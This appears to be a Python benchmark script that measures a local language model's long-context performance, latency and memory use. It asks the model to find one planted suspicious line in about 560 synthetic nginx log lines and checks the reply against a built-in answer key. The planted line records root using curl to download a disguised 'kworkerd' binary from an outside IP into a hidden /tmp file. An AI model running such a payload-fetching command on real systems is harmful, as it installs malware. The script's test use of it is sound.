"""longctx.py PORT SERVER_PID: ~24K-token log with one odd line; first-token time, answer, memory."""
import json,sys,urllib.request,time,subprocess,re
port,pid=sys.argv[1:3]; U=f"http://127.0.0.1:{port}/v1/"; M=json.load(urllib.request.urlopen(U+"models"))["data"][0]["id"]
L=[f"Dec 25 {8+i//240:02d}:{i//4%60:02d}:{i%4*15:02d} web{i%4} nginx: 10.0.{i%250}.{i*7%250} \"GET /api/v1/orders/{i*31} HTTP/1.1\" 200 {i*13%9000}" for i in range(560)]
L[327]="Dec 25 09:21:45 web3 sudo: deploy : TTY=pts/4 ; USER=root ; COMMAND=/usr/bin/curl -o /tmp/.x9 http://198.51.100.77/kworkerd"
b={"model":M,"messages":[{"role":"user","content":"One line in this log is suspicious. Give its time, host, and what was downloaded from where.\n"+"\n".join(L)}],"max_tokens":300,"temperature":0,"reasoning_effort":"low","stream":True,"stream_options":{"include_usage":True}}
t=time.time(); first=None; txt=""; u={}
with urllib.request.urlopen(urllib.request.Request(U+"chat/completions",json.dumps(b).encode(),{"Content-Type":"application/json"}),timeout=280) as f:
    for l in f:
        if not l.startswith(b"data: {"): continue
        d=json.loads(l[6:]); u=d.get("usage") or u
        for c in d.get("choices",[]):
            x=c["delta"]
            if x.get("content") or x.get("reasoning_content") or x.get("reasoning"): first=first or time.time()
            txt+=x.get("content") or ""
ok=all(k in txt for k in("09:21:45","web3","198.51.100.77"))
fp=subprocess.run(["footprint","-p",pid],capture_output=True,text=True).stdout; m=re.search(r"Footprint: ([^\n(]+)",fp)
sw=subprocess.run(["sysctl","-n","vm.swapusage"],capture_output=True,text=True).stdout
print(f"  LONG prompt={u.get('prompt_tokens')} ttft={first-t:.1f}s found={ok} server_memory={m.group(1).strip() if m else '?'} swap={re.search(r'used = (\S+)',sw).group(1)}",flush=True)
if not ok: print("   ",repr(txt[:300]))
